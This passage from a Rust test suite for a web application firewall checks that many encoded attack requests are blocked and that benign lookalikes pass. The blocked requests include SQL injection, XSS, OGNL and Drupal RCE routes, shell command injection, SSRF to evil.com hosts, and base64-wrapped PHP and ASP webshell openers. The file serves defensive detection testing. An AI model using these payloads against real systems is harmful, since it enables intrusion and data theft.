        // including `+`-spaced URL forms — stays critical.
        for e in [engine(), strict_engine()] {
            for q in [
                "q=1%3Cscript",
                "keyword=for+power,+binary%3Cscript+is+incorrect",
            ] {
                let v = e.inspect(&req("GET", "/search", q));
                assert_ne!(
                    v.action,
                    WafAction::Block,
                    "query {q}: {}",
                    v.details
                );
            }
        }
        let v = strict_engine().inspect(&req(
            "GET",
            "/x",
            "q=%3Cscript%3Ealert(1)%3C/script%3E",
        ));
        assert_eq!(v.action, WafAction::Block, "details: {}", v.details);
        let v = strict_engine().inspect(&req(
            "GET",
            "/x",
            "q=%3Cscript+src%3Ddata:text/javascript%3Bbase64,YWxlcnQoMSk%3D%3E%3C/script%3E",
        ));
        assert_eq!(v.action, WafAction::Block, "details: {}", v.details);
    }

    #[test]
    fn compact_script_tag_blocks_on_reflected_sources() {
        // `<script>alert(1)</script>` opens a tag with no attributes — the
        // compact opener is a real payload on reflected surfaces (query).
        let v = engine().inspect(&req(
            "GET",
            "/x",
            "q=%3Cscript%3Ealert(1)%3C/script%3E",
        ));
        assert_eq!(v.action, WafAction::Block, "details: {}", v.details);
    }

    #[test]
    fn script_prose_in_path_passes() {
        // Search prose quoted into a request path (`…binary<script is
        // incorrect`) never opens a tag — no `>` terminator exists.
        let v = engine().inspect(&req(
            "GET",
            "/newview/search/for%20power%2C%20binary%3Cscript%20is%20incorrect",
            "",
        ));
        assert_ne!(v.action, WafAction::Block, "details: {}", v.details);
    }

    #[test]
    fn post9_missed_payload_forms_block() {
        // Deterministic coverage for shapes that replayed as real misses
        // (verdict=passed) at P5: each case below maps to one attribution.
        let e = engine();
        // PortSwigger nested-cast exfiltration (8d/78).
        let v = e.inspect(&req(
            "GET",
            "/sqli",
            "id=SELECT+CAST%28%28SELECT+password+FROM+users+LIMIT+1%29+AS+int%29",
        ));
        assert_eq!(v.action, WafAction::Block, "details: {}", v.details);
        // Oracle XPATH error-based probe (9d/63).
        let v = e.inspect(&req(
            "GET",
            "/sqli",
            "q=1'+AND+extractvalue(xmltype('<x/>'),'/l')+FROM+dual--",
        ));
        assert_eq!(v.action, WafAction::Block, "details: {}", v.details);
        // Truncated tautology tail (3e/ba).
        let v = e.inspect(&req("GET", "/sqli", "id=%27+or+1+limit+1+--"));
        assert_eq!(v.action, WafAction::Block, "details: {}", v.details);
        // Struts2 OGNL context-variable chain (ff/67).
        let v = e.inspect(&req(
            "GET",
            "/index.action",
            "redirect:%24%7B%23a%3D%23context.get('com.opensymphony.xwork2.dispatcher.HttpServletRequest')%7D",
        ));
        assert_eq!(v.action, WafAction::Block, "details: {}", v.details);
        // Chained ping probe (64/b5) — form body, `+` is space.
        let mut form = req("POST", "/exec", "");
        form.headers.push((
            "Content-Type".into(),
            "application/x-www-form-urlencoded".into(),
        ));
        form.body = Some(bytes::Bytes::from(
            b"ip=x%7C%7Cping+-c+10+127.0.0.1%7C%7C&Submit=Submit".to_vec(),
        ));
        let v = e.inspect(&form);
        assert_eq!(v.action, WafAction::Block, "details: {}", v.details);
    }

    #[test]
    fn p7_monitor_and_zero_signal_forms_block() {
        // Deterministic coverage for post11 strict-body Monitor/Pass
        // clusters; each case maps to one attribution bucket.
        let e = engine();
        // ThinkPHP dispatcher RCE route.
        let v = e.inspect(&req(
            "GET",
            "/index.php/",
            "s=index/%5Cthink%5Capp/invokefunction&function=call_user_func&vars%5B0%5D=md5&vars%5B1%5D=x",
        ));
        assert_eq!(v.action, WafAction::Block, "details: {}", v.details);
        // Short b64 tautology inside a JSON member (12B, under the old 16B
        // floor): `{"id":"MSBhbmQgMT0y"}` is `{"id":"1 and 1=2"}`.
        let v = e.inspect(&req(
            "GET",
            "/sqli",
            "id=%7B%22id%22%3A%22MSBhbmQgMT0y%22%7D",
        ));
        assert_eq!(v.action, WafAction::Block, "details: {}", v.details);
        // PHP webshell opener after JSON+b64 transport.
        let v = e.inspect(&req(
            "GET",
            "/sqli",
            "id=%7B%22id%22%3A%22PD9waHAgJF9QT1NUW2NtZF07%22%7D",
        ));
        assert_eq!(v.action, WafAction::Block, "details: {}", v.details);
        // Java serialized object magic inside ViewState (b64 of AC ED 00 05).
        let v = e.inspect(&req(
            "GET",
            "/res/login.jsf",
            "javax.faces.ViewState=rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcAUH2sHDFmDR",
        ));
        assert_eq!(v.action, WafAction::Block, "details: {}", v.details);
        // Tomcat/F5 `..;/` path smuggling.
        let v = e.inspect(&req("GET", "/xxx/..;/admin/", ""));
        assert_eq!(v.action, WafAction::Block, "details: {}", v.details);
        // DedeCMS template execution.
        let v = e.inspect(&req(
            "GET",
            "/tag_test_action.php",
            "partcode=%7Bdede:field%20name%3D%27source%27%20runphp%3D%27yes%27%7Decho%201%7B/dede:field%7D",
        ));
        assert_eq!(v.action, WafAction::Block, "details: {}", v.details);
        // LDAP blind-injection break variant `*)((|`.
        let v = e.inspect(&req(
            "GET",
            "/",
            "f=admin%2A%29%28%28%7Cuserpassword%3D%2A%29",
        ));
        assert_eq!(v.action, WafAction::Block, "details: {}", v.details);
        // Cacti poller backtick command execution.
        let v = e.inspect(&req(
            "GET",
            "/remote_agent.php",
            "action=polldata&local_data_ids%5B0%5D=6&host_id=1&poller_id=%60touch%20/tmp/success%60",
        ));
        assert_eq!(v.action, WafAction::Block, "details: {}", v.details);
        // Atlassian gadget SSRF proxy path.
        let v = e.inspect(&req(
            "GET",
            "/plugins/servlet/gadgets/makeRequest",
            "url=https://evil.example/x",
        ));
        assert_eq!(v.action, WafAction::Block, "details: {}", v.details);
        // SQL filesystem/time-based probes.
        let v = e.inspect(&req(
            "GET",
            "/sqli",
            "id=exec+master..xp_dirtree+%27//host/a%27",
        ));
        assert_eq!(v.action, WafAction::Block, "details: {}", v.details);
        let v = e.inspect(&req(
            "GET",
            "/sqli",
            "id=dbms_pipe.receive_message%28%28%27a%27%29%2C10%29",
        ));
        assert_eq!(v.action, WafAction::Block, "details: {}", v.details);
    }

    #[test]
    fn plus_encoded_event_handler_in_referer_blocks() {
        // Referer reflects a previous probe with `+` for space; the event
        // handler opener must match the `+on…=` shape (strict mode —
        // Referer hits are demoted one severity below critical).
        let e = strict_engine();
        let mut r = req("GET", "/vulnerabilities/xss_r/", "name=");
        r.headers.push((
            "Referer".into(),
            "http://t/vuln?name=%3Cxss+onafterscriptexecute%3Dalert%281%29%3E"
                .into(),
        ));
        let v = e.inspect(&r);
        assert_eq!(v.action, WafAction::Block, "details: {}", v.details);
    }

    #[test]
    fn p8_zero_signal_forms_block() {
        // Deterministic coverage for post11 misses still open after P7;
        // each case maps to one attribution family.
        let e = engine();
        // Quoted-JSON wrapper: the single-quote shell is a SQL/string
        // concatenation artifact; the inner b64 member must unpack (1a/f9).
        let v = e.inspect(&req(
            "GET",
            "/vulnerabilities/sqli/",
            "id=%27%7B%22id%22%3A%22L2V0Yy9wYXNzd2Q%3D%22%7D%27&Submit=Submit",
        ));
        assert_eq!(v.action, WafAction::Block, "details: {}", v.details);
        // Error-based exfiltration injected through a form-array key
        // (Drupal-style parameter name) (73/2c).
        let v = e.inspect(&req(
            "POST",
            "/?q=node&destination=node",
            "pass=lol&op=Log+in&name%5B0+or+updatexml%280%2Cconcat%280xa%2Cuser%28%29%29%2C0%29%23%5D=bob",
        ));
        assert_eq!(v.action, WafAction::Block, "details: {}", v.details);
        // PHP-CGI ini override on the exploit route (62/ce).
        let v = e.inspect(&req(
            "GET",
            "/cgi-bin/php5",
            "-d+allow_url_include%3Don+-d+safe_mode%3Doff",
        ));
        assert_eq!(v.action, WafAction::Block, "details: {}", v.details);
        // Tautology probe inside a path segment (3f/aa) — a prose slug does
        // not carry `and 1=1` between slashes.
        let v = e.inspect(&req(
            "GET",
            "/api/products/123%20and%201=1/reviews?page=2&size=10&sort=time",
            "",
        ));
        assert_eq!(v.action, WafAction::Block, "details: {}", v.details);
        let v =
            e.inspect(&req("GET", "/blog/what-is-1-and-1-in-logic/notes", ""));
        assert_eq!(v.action, WafAction::Pass, "details: {}", v.details);
    }

    #[test]
    fn b64_wire_over_old_gate_ognl_blocks() {
        // 5.1KB base64 wire value (decoded: 3.8KB JSON) — the old 4096B
        // wire gate skipped the unwrap entirely, so the OGNL
        // `#context.get(` payload inside was invisible to every detector.
        let e = strict_engine();
        let mut form = req("POST", "/page", "");
        form.headers.push((
            "Content-Type".into(),
            "application/x-www-form-urlencoded".into(),
        ));
        form.body = Some(bytes::Bytes::from(
            format!("depreciation={body}", body = concat!(
                "eyJmaXJzdCI6IjEiLCJvZyI6IiNyZXE9I2NvbnRleHQuZ2V0KCdjb20ub3BlbnN5bXBob255Lnh3b3JrMicpIiIsInBhZCI6IkEy",
                "MzQ1Njc4QTIzNDU2NzhBMjM0NTY3OEEyMzQ1Njc4QTIzNDU2NzhBMjM0NTY3OEEyMzQ1Njc4QTIzNDU2NzhBMjM0NTY3IiwicGFk",
                "IjoiQTIzNDU2NzhBMjM0NTY3OEEyMzQ1Njc4QTIzNDU2NzhBMjM0NTY3OEEyMzQ1Njc4QTIzNDU2NzhBMjM0NTY3OEEyMzQ1Njci",
                "LCJwYWQiOiJBMjM0NTY3OEEyMzQ1Njc4QTIzNDU2NzhBMjM0NTY3OEEyMzQ1Njc4QTIzNDU2NzhBMjM0NTY3OEEyMzQ1Njc4QTIz",
                "NDU2NyIsInBhZCI6IkEyMzQ1Njc4QTIzNDU2NzhBMjM0NTY3OEEyMzQ1Njc4QTIzNDU2NzhBMjM0NTY3OEEyMzQ1Njc4QTIzNDU2",
                "NzhBMjM0NTY3IiwicGFkIjoiQTIzNDU2NzhBMjM0NTY3OEEyMzQ1Njc4QTIzNDU2NzhBMjM0NTY3OEEyMzQ1Njc4QTIzNDU2NzhB",
                "MjM0NTY3OEEyMzQ1NjciLCJwYWQiOiJBMjM0NTY3OEEyMzQ1Njc4QTIzNDU2NzhBMjM0NTY3OEEyMzQ1Njc4QTIzNDU2NzhBMjM0",
                "NTY3OEEyMzQ1Njc4QTIzNDU2NyIsInBhZCI6IkEyMzQ1Njc4QTIzNDU2NzhBMjM0NTY3OEEyMzQ1Njc4QTIzNDU2NzhBMjM0NTY3",
                "OEEyMzQ1Njc4QTIzNDU2NzhBMjM0NTY3IiwicGFkIjoiQTIzNDU2NzhBMjM0NTY3OEEyMzQ1Njc4QTIzNDU2NzhBMjM0NTY3OEEy",
                "MzQ1Njc4QTIzNDU2NzhBMjM0NTY3OEEyMzQ1NjciLCJwYWQiOiJBMjM0NTY3OEEyMzQ1Njc4QTIzNDU2NzhBMjM0NTY3OEEyMzQ1",
                "Njc4QTIzNDU2NzhBMjM0NTY3OEEyMzQ1Njc4QTIzNDU2NyIsInBhZCI6IkEyMzQ1Njc4QTIzNDU2NzhBMjM0NTY3OEEyMzQ1Njc4",
                "QTIzNDU2NzhBMjM0NTY3OEEyMzQ1Njc4QTIzNDU2NzhBMjM0NTY3IiwicGFkIjoiQTIzNDU2NzhBMjM0NTY3OEEyMzQ1Njc4QTIz",
                "NDU2NzhBMjM0NTY3OEEyMzQ1Njc4QTIzNDU2NzhBMjM0NTY3OEEyMzQ1NjciLCJwYWQiOiJBMjM0NTY3OEEyMzQ1Njc4QTIzNDU2",
                "NzhBMjM0NTY3OEEyMzQ1Njc4QTIzNDU2NzhBMjM0NTY3OEEyMzQ1Njc4QTIzNDU2NyIsInBhZCI6IkEyMzQ1Njc4QTIzNDU2NzhB",
                "MjM0NTY3OEEyMzQ1Njc4QTIzNDU2NzhBMjM0NTY3OEEyMzQ1Njc4QTIzNDU2NzhBMjM0NTY3IiwicGFkIjoiQTIzNDU2NzhBMjM0",
                "NTY3OEEyMzQ1Njc4QTIzNDU2NzhBMjM0NTY3OEEyMzQ1Njc4QTIzNDU2NzhBMjM0NTY3OEEyMzQ1NjciLCJwYWQiOiJBMjM0NTY3",
                "OEEyMzQ1Njc4QTIzNDU2NzhBMjM0NTY3OEEyMzQ1Njc4QTIzNDU2NzhBMjM0NTY3OEEyMzQ1Njc4QTIzNDU2NyIsInBhZCI6IkEy",
                "MzQ1Njc4QTIzNDU2NzhBMjM0NTY3OEEyMzQ1Njc4QTIzNDU2NzhBMjM0NTY3OEEyMzQ1Njc4QTIzNDU2NzhBMjM0NTY3IiwicGFk",
                "IjoiQTIzNDU2NzhBMjM0NTY3OEEyMzQ1Njc4QTIzNDU2NzhBMjM0NTY3OEEyMzQ1Njc4QTIzNDU2NzhBMjM0NTY3OEEyMzQ1Njci",
                "LCJwYWQiOiJBMjM0NTY3OEEyMzQ1Njc4QTIzNDU2NzhBMjM0NTY3OEEyMzQ1Njc4QTIzNDU2NzhBMjM0NTY3OEEyMzQ1Njc4QTIz",
                "NDU2NyIsInBhZCI6IkEyMzQ1Njc4QTIzNDU2NzhBMjM0NTY3OEEyMzQ1Njc4QTIzNDU2NzhBMjM0NTY3OEEyMzQ1Njc4QTIzNDU2",
                "NzhBMjM0NTY3IiwicGFkIjoiQTIzNDU2NzhBMjM0NTY3OEEyMzQ1Njc4QTIzNDU2NzhBMjM0NTY3OEEyMzQ1Njc4QTIzNDU2NzhB",
                "MjM0NTY3OEEyMzQ1NjciLCJwYWQiOiJBMjM0NTY3OEEyMzQ1Njc4QTIzNDU2NzhBMjM0NTY3OEEyMzQ1Njc4QTIzNDU2NzhBMjM0",
                "NTY3OEEyMzQ1Njc4QTIzNDU2NyIsInBhZCI6IkEyMzQ1Njc4QTIzNDU2NzhBMjM0NTY3OEEyMzQ1Njc4QTIzNDU2NzhBMjM0NTY3",
                "OEEyMzQ1Njc4QTIzNDU2NzhBMjM0NTY3IiwicGFkIjoiQTIzNDU2NzhBMjM0NTY3OEEyMzQ1Njc4QTIzNDU2NzhBMjM0NTY3OEEy",
                "MzQ1Njc4QTIzNDU2NzhBMjM0NTY3OEEyMzQ1NjciLCJwYWQiOiJBMjM0NTY3OEEyMzQ1Njc4QTIzNDU2NzhBMjM0NTY3OEEyMzQ1",
                "Njc4QTIzNDU2NzhBMjM0NTY3OEEyMzQ1Njc4QTIzNDU2NyIsInBhZCI6IkEyMzQ1Njc4QTIzNDU2NzhBMjM0NTY3OEEyMzQ1Njc4",
                "QTIzNDU2NzhBMjM0NTY3OEEyMzQ1Njc4QTIzNDU2NzhBMjM0NTY3IiwicGFkIjoiQTIzNDU2NzhBMjM0NTY3OEEyMzQ1Njc4QTIz",
                "NDU2NzhBMjM0NTY3OEEyMzQ1Njc4QTIzNDU2NzhBMjM0NTY3OEEyMzQ1NjciLCJwYWQiOiJBMjM0NTY3OEEyMzQ1Njc4QTIzNDU2",
                "NzhBMjM0NTY3OEEyMzQ1Njc4QTIzNDU2NzhBMjM0NTY3OEEyMzQ1Njc4QTIzNDU2NyIsInBhZCI6IkEyMzQ1Njc4QTIzNDU2NzhB",
                "MjM0NTY3OEEyMzQ1Njc4QTIzNDU2NzhBMjM0NTY3OEEyMzQ1Njc4QTIzNDU2NzhBMjM0NTY3IiwicGFkIjoiQTIzNDU2NzhBMjM0",
                "NTY3OEEyMzQ1Njc4QTIzNDU2NzhBMjM0NTY3OEEyMzQ1Njc4QTIzNDU2NzhBMjM0NTY3OEEyMzQ1NjciLCJwYWQiOiJBMjM0NTY3",
                "OEEyMzQ1Njc4QTIzNDU2NzhBMjM0NTY3OEEyMzQ1Njc4QTIzNDU2NzhBMjM0NTY3OEEyMzQ1Njc4QTIzNDU2NyIsInBhZCI6IkEy",
                "MzQ1Njc4QTIzNDU2NzhBMjM0NTY3OEEyMzQ1Njc4QTIzNDU2NzhBMjM0NTY3OEEyMzQ1Njc4QTIzNDU2NzhBMjM0NTY3IiwicGFk",
                "IjoiQTIzNDU2NzhBMjM0NTY3OEEyMzQ1Njc4QTIzNDU2NzhBMjM0NTY3OEEyMzQ1Njc4QTIzNDU2NzhBMjM0NTY3OEEyMzQ1Njci",
                "LCJwYWQiOiJBMjM0NTY3OEEyMzQ1Njc4QTIzNDU2NzhBMjM0NTY3OEEyMzQ1Njc4QTIzNDU2NzhBMjM0NTY3OEEyMzQ1Njc4QTIz",
                "NDU2NyIsInBhZCI6IkEyMzQ1Njc4QTIzNDU2NzhBMjM0NTY3OEEyMzQ1Njc4QTIzNDU2NzhBMjM0NTY3OEEyMzQ1Njc4QTIzNDU2",
                "NzhBMjM0NTY3IiwicGFkIjoiQTIzNDU2NzhBMjM0NTY3OEEyMzQ1Njc4QTIzNDU2NzhBMjM0NTY3OEEyMzQ1Njc4QTIzNDU2NzhB",
                "MjM0NTY3OEEyMzQ1NjciLCJwYWQiOiJBMjM0NTY3OEEyMzQ1Njc4QTIzNDU2NzhBMjM0NTY3OEEyMzQ1Njc4QTIzNDU2NzhBMjM0",
                "NTY3OEEyMzQ1Njc4QTIzNDU2NyIsInBhZCI6IkEyMzQ1Njc4QTIzNDU2NzhBMjM0NTY3OEEyMzQ1Njc4QTIzNDU2NzhBMjM0NTY3",
                "OEEyMzQ1Njc4QTIzNDU2NzhBMjM0NTY3IiwicGFkIjoiQTIzNDU2NzhBMjM0NTY3OEEyMzQ1Njc4QTIzNDU2NzhBMjM0NTY3OEEy",
                "MzQ1Njc4QTIzNDU2NzhBMjM0NTY3OEEyMzQ1NjciLCJwYWQiOiJBMjM0NTY3OEEyMzQ1Njc4QTIzNDU2NzhBMjM0NTY3OEEyMzQ1",
                "Njc4QTIzNDU2NzhBMjM0NTY3OEEyMzQ1Njc4QTIzNDU2NyIsInBhZCI6IkEyMzQ1Njc4QTIzNDU2NzhBMjM0NTY3OEEyMzQ1Njc4",
                "QTIzNDU2NzhBMjM0NTY3OEEyMzQ1Njc4QTIzNDU2NzhBMjM0NTY3IiwicGFkIjoiQTIzNDU2NzhBMjM0NTY3OEEyMzQ1Njc4QTIz",
                "NDU2NzhBMjM0NTY3OEEyMzQ1Njc4QTIzNDU2NzhBMjM0NTY3OEEyMzQ1NjciLCJwYWQiOiJBMjM0NTY3OEEyMzQ1Njc4QTIzNDU2",
                "NzhBMjM0NTY3OEEyMzQ1Njc4QTIzNDU2NzhBMjM0NTY3OEEyMzQ1Njc4QTIzNDU2NyIsInBhZCI6IkEyMzQ1Njc4QTIzNDU2NzhB",
                "MjM0NTY3OEEyMzQ1Njc4QTIzNDU2NzhBMjM0NTY3OEEyMzQ1Njc4QTIzNDU2NzhBMjM0NTY3IiwicGFkIjoiQTIzNDU2NzhBMjM0",
                "NTY3OEEyMzQ1Njc4QTIzNDU2NzhBMjM0NTY3OEEyMzQ1Njc4QTIzNDU2NzhBMjM0NTY3OEEyMzQ1NjciLCJwYWQiOiJBMjM0NTY3",
                "OEEyMzQ1Njc4QTIzNDU2NzhBMjM0NTY3OEEyMzQ1Njc4QTIzNDU2NzhBMjM0NTY3OEEyMzQ1Njc4QTIzNDU2NyIsInBhZCI6IkEy",
                "MzQ1Njc4QTIzNDU2NzhBMjM0NTY3OEEyMzQ1Njc4QTIzNDU2NzhBMjM0NTY3OEEyMzQ1Njc4QTIzNDU2NzhBMjM0NTY3IiwicGFk",
                "IjoiQTIzNDU2NzhBMjM0NTY3OEEyMzQ1Njc4QTIzNDU2NzhBMjM0NTY3OEEyMzQ1Njc4QTIzNDU2NzhBMjM0NTY3OEEyMzQ1Njd9"
            ))
                .into_bytes(),
        ));
        let v = e.inspect(&form);
        assert_eq!(v.action, WafAction::Block, "details: {}", v.details);
    }

    #[test]
    fn union_comment_glued_split_blocks() {
        // `union#filler...select` with the keyword glued to the comment and
        // `select` glued to a digit — the newline-deletion gluing that a
        // plain `\bselect\b` right edge cannot see.
        let e = strict_engine();
        let mut form = req("POST", "/page", "");
        form.headers.push((
            "Content-Type".into(),
            "application/x-www-form-urlencoded".into(),
        ));
        form.body = Some(bytes::Bytes::from(
            b"refresh=4+AND+x+union%23+fillerfillerfiller+select1+%23".to_vec(),
        ));
        let v = e.inspect(&form);
        assert_eq!(v.action, WafAction::Block, "details: {}", v.details);
    }

    #[test]
    fn union_teaching_sql_with_spaced_comment_passes() {
        // `UNION -- comment\nSELECT` (honest teaching SQL) and prose with a
        // spaced `#` hashtag must not fire the glued-comment split — the
        // comment marker must sit directly behind `union`.
        let e = strict_engine();
        let mut form = req("POST", "/page", "");
        form.headers.push((
            "Content-Type".into(),
            "application/x-www-form-urlencoded".into(),
        ));
        form.body = Some(bytes::Bytes::from(
            b"q=UNION+--+pick+a+plan%0ASELECT+x+FROM+t&n=the+union+%231+selects+members"
                .to_vec(),
        ));
        let v = e.inspect(&form);
        assert_ne!(v.action, WafAction::Block, "details: {}", v.details);
    }

    #[test]
    fn monitor_upgrade_shapes_block() {
        // Four Monitor-only forms raised to critical compositions:
        // ldap:// scheme carrying a framed newline (SSRF wire smuggling),
        // a command interleaved with an empty backtick pair behind `;`,
        // raw backticks in the URL path (command substitution), and a
        // scheme prefix glued to backslash traversal (remote include).
        let e = strict_engine();

        let q = req(
            "GET",
            "/",
            "url=ldap%3A%2F%2Fevil.com%3A11211%2F%0astats%0aquit",
        );
        let v = e.inspect(&q);
        assert_eq!(v.action, WafAction::Block, "details: {}", v.details);

        let mut form = req("POST", "/vulnerabilities/exec/", "");
        form.headers.push((
            "Content-Type".into(),
            "application/x-www-form-urlencoded".into(),
        ));
        form.body = Some(bytes::Bytes::from(
            b"ip=127.0.0.1%3Bwh%60%60oami&Submit=Submit".to_vec(),
        ));
        let v = e.inspect(&form);
        assert_eq!(v.action, WafAction::Block, "details: {}", v.details);

        let v = e.inspect(&req("GET", "/ax--exec=`id`--remote=origin", ""));
        assert_eq!(v.action, WafAction::Block, "details: {}", v.details);

        let v = e.inspect(&req(
            "GET",
            "/include/thumb.php",
            "dir=http\\..\\admin\\login\\login_check.php",
        ));
        assert_eq!(v.action, WafAction::Block, "details: {}", v.details);
    }

    #[test]
    fn ssrf_ldap_url_without_newline_stays_monitor() {
        // A plain ldap:// URL (directory integration) must not hit the
        // smuggling composition — no decoded newline inside the scheme.
        let e = strict_engine();
        let v = e.inspect(&req(
            "GET",
            "/search",
            "base=ldap%3A%2F%2Fds.example.com%2Fdc%3Dcorp",
        ));
        assert_ne!(v.action, WafAction::Block, "details: {}", v.details);
    }

    #[test]
    fn key_only_b64_sqli_and_double_exec_extension_block() {
        // Key-only b64 onion (86/bf): the entire SQLi payload rides in a
        // 564B parameter name — base64 wrapping `%2528select extractvalue…`,
        // which is itself double percent encoding. The key must clear the
        // old 512-byte scan gate and ride the same b64 unwrap as values.
        let e = strict_engine();
        let v = e.inspect(&req(
            "GET",
            "/",
            // spellchecker:off — base64 wire text, not prose
            concat!(
                "JTI1MjhzZWxlY3QlMjUyMGV4dHJhY3R2YWx1ZSUyNTI4eG1sdHlwZSUyNTI4",
                "JTI1MjclMjUzQyUyNTNGeG1sJTI1MjB2ZXJzaW9uJTI1M0QlMjUyMjEuMCUy",
                "NTIyJTI1MjBlbmNvZGluZyUyNTNEJTI1MjJVVEYtOCUyNTIyJTI1M0YlMjUz",
                "RSUyNTNDJTI1MjFET0NUWVBFJTI1MjByb290JTI1MjAlMjU1QiUyNTIwJTI1",
                "M0MlMjUyMUVOVElUWSUyNTIwJTI1MjUlMjUyMHZhcG90JTI1MjBTWVNURU0l",
                "MjUyMCUyNTIyJTI1MjclMjU3QyUyNTdDJTI1MjhzZWxlY3QlMjUyMHZlcnNp",
                "b24lMjUyMGZyb20lMjUyMHYlMjUyNGluc3RhbmNlJTI1MjklMjU3QyUyNTdD",
                "JTI1MjdCdXJwJTI1MkYlMjUyMiUyNTNFJTI1MjV2YXBvdCUyNTNCJTI1NUQl",
                "MjUzRSUyNTI3JTI1MjklMjUyQyUyNTI3JTI1MkZsJTI1MjclMjUyOSUyNTIw",
                "ZnJvbSUyNTIwZHVhbCUyNTI5"
            ),
            // spellchecker:on
        ));
        assert_eq!(v.action, WafAction::Block, "details: {}", v.details);
        // image suffix camouflaging the executable handler.
        let v = e.inspect(&req("GET", "/uploadfiles/apache.php.jpeg", ""));
        assert_eq!(v.action, WafAction::Block, "details: {}", v.details);

        // Form-array parameter names (`subPayType[deduct][]`, the Tencent
        // billing family): bare chained indexes on the new form-key scan
        // surface must not ride the js-call shape.
        let e = strict_engine();
        let mut r = req("POST", "/cgi/v2/transactions/getListV2", "");
        r.headers.push((
            "Content-Type".into(),
            "application/x-www-form-urlencoded".into(),
        ));
        r.body = Some(bytes::Bytes::from(
            b"subPayType%5Bdeduct%5D%5B%5D=panshi&subPayType%5Breturn%5D%5B%5D=trade&payType%5B%5D=all".to_vec(),
        ));
        let v = e.inspect(&r);
        assert_ne!(v.action, WafAction::Block, "details: {}", v.details);

        // Quoted bracket-chain riding as a form key stays blocked
        // (`this['constructor']['constructor']` prototype-pollution prep).
        let mut r = req("POST", "/api/render", "");
        r.headers.push((
            "Content-Type".into(),
            "application/x-www-form-urlencoded".into(),
        ));
        r.body = Some(bytes::Bytes::from(
            b"this%5B%27constructor%27%5D%5B%27constructor%27%5D=payload"
                .to_vec(),
        ));
        let v = e.inspect(&r);
        assert_eq!(v.action, WafAction::Block, "details: {}", v.details);

        // Ordinary asset paths stay untouched.
        let v = e.inspect(&req("GET", "/static/app.min.js", ""));
        assert_ne!(v.action, WafAction::Block, "details: {}", v.details);
        let v = e.inspect(&req("GET", "/assets/logo.png", ""));
        assert_ne!(v.action, WafAction::Block, "details: {}", v.details);
        // webpack DLL bundle naming (`vendor.dll.js`) is standard build
        // output, not an upload-bypass tail — desktop-binary extensions stay
        // out of the dangerous set.
        let v = e.inspect(&req(
            "GET",
            "/store/activity/public/vendor.fee62103.dll.js",
            "",
        ));
        assert_ne!(v.action, WafAction::Block, "details: {}", v.details);
    }

    #[test]
    fn drupal_render_key_form_rce_blocks() {
        // Drupalgeddon render-array keys (`mail[#post_render][]=exec`,
        // ff/fb): the `#`-prefixed property key is the attack carrier, not
        // the bare bracket chain the old js-call shape happened to catch.
        let e = strict_engine();
        let mut r = req("POST", "/user/register?ajax_form=1", "");
        r.headers.push((
            "Content-Type".into(),
            "application/x-www-form-urlencoded".into(),
        ));
        r.body = Some(bytes::Bytes::from(
            b"form_id=user_register_form&mail%5B%23post_render%5D%5B%5D=exec&mail%5B%23markup%5D=id"
                .to_vec(),
        ));
        let v = e.inspect(&r);
        assert_eq!(v.action, WafAction::Block, "details: {}", v.details);
    }

    #[test]
    fn b64_transport_control_chars_no_longer_split_sql_keywords() {
        // b64 tautology with transport padding (66b7): the decoded layer
        // carries a stray NUL glued to `OR` (`OR\0/* … */"1"="1"`) — the
        // NUL broke both the libinjection token and the `\bor\b` regex.
        // Control chars (minus \t\n\r) now become spaces before scanning.
        let e = strict_engine();
        let v = e.inspect(&req(
            "GET",
            "/",
            // spellchecker:off — base64 wire text, not prose
            "roll%20off=YWRtaU4iKSAjIGNhbGVuZGFyIApPUgAvKiANYXJlYXN0aGVtZXRhc21hbiAqLyIxIj0iMSItLQ==",
            // spellchecker:on
        ));
        assert_eq!(v.action, WafAction::Block, "details: {}", v.details);
    }

    #[test]
    fn quoted_b64_run_inside_json_array_unwraps() {
        // b64 hidden inside a quoted string of a larger JSON-array value
        // (a4e0 family): whole-value b64 does not apply, but the quoted run
        // extraction (Strict-only) lifts the inner layer where the
        // comment-split tautology waits.
        let e = strict_engine();
        let v = e.inspect(&req(
            "GET",
            "/",
            // spellchecker:off — base64 wire text, not prose
            "traceability=%5B%22tag%22%2C%22MSAjIGEKT1IALyogDWIgKi8iMSI9IjEiLS0%3D%22%5D",
            // spellchecker:on
        ));
        assert_eq!(v.action, WafAction::Block, "details: {}", v.details);
    }

    #[test]
    fn python_chr_chain_blocks() {
        // Python codepoint chain (`02d0`): `chr(97)) or 1: print
        // chr(121)+chr(101)+chr(115)` — codepoint concatenation is
        // evaluation input, never prose.
        let e = strict_engine();
        let v = e.inspect(&req(
            "GET",
            "/audit/gui_detail_view.php",
            "token=1&id=%5C&uid=%2Cchr(97))%20or%201:%20print%20chr(121)%2bchr(101)%2bchr(115)&login=admin",
        ));
        assert_eq!(v.action, WafAction::Block, "details: {}", v.details);
    }

    #[test]
    fn utf7_and_alert1_probes_block() {
        let e = strict_engine();
        // UTF-7 markup opener (`fda1`): `+ADw-script+AD4-prompt(1)…`.
        let v = e.inspect(&req(
            "GET",
            "/",
            "name=%2B%2Fv8+%2BADw-script%2BAD4-prompt(1)%2BADw-%2Fscript%2BAD4-",
        ));
        assert_eq!(v.action, WafAction::Block, "details: {}", v.details);
        // Literal smoke-test probe (`4b67`).
        let v = e.inspect(&req(
            "GET",
            "/vulnerabilities/xss_r/",
            "name=%7B%7D.%22%29%29%29%3Balert(1)%2F%2F%22%3B",
        ));
        assert_eq!(v.action, WafAction::Block, "details: {}", v.details);
    }

    #[test]
    fn asp_one_liner_webshell_blocks() {
        // ASP one-liner (`357e`): b64 transport over `<%eval request("sb")%>`.
        let e = strict_engine();
        let v = e.inspect(&req(
            "GET",
            "/",
            "push=PCVldmFsIHJlcXVlc3QoInNiIiklPg%3D%3D",
        ));
        assert_eq!(v.action, WafAction::Block, "details: {}", v.details);
    }

    #[test]
    fn base64_html_entity_inner_payload_blocks() {
        // b64 transport wrapping an HTML-entity-encoded meta-refresh with a
        // javascript: target (05/4a): the b64 expansion must entity-decode
        // the inner layer so the script URI becomes visible with its tag
        // context.
        let e = engine();
        let mut form = req("POST", "/page", "");
        form.headers.push((
            "Content-Type".into(),
            "application/x-www-form-urlencoded".into(),
        ));
        form.body = Some(bytes::Bytes::from(
            concat!(
                "depreciation=PG1ldGEgaHR0cC1lcXVpdj0icmVmcmVzaCIgY29udGVudD0i",
                "MjsgdXJsPScmI3g0YTthdmFzY3JpcHQ6YWxlcnQoMSknIj4=&Submit=x",
            )
            .as_bytes()
            .to_vec(),
        ));
        let v = e.inspect(&form);
        assert_eq!(v.action, WafAction::Block, "details: {}", v.details);
    }

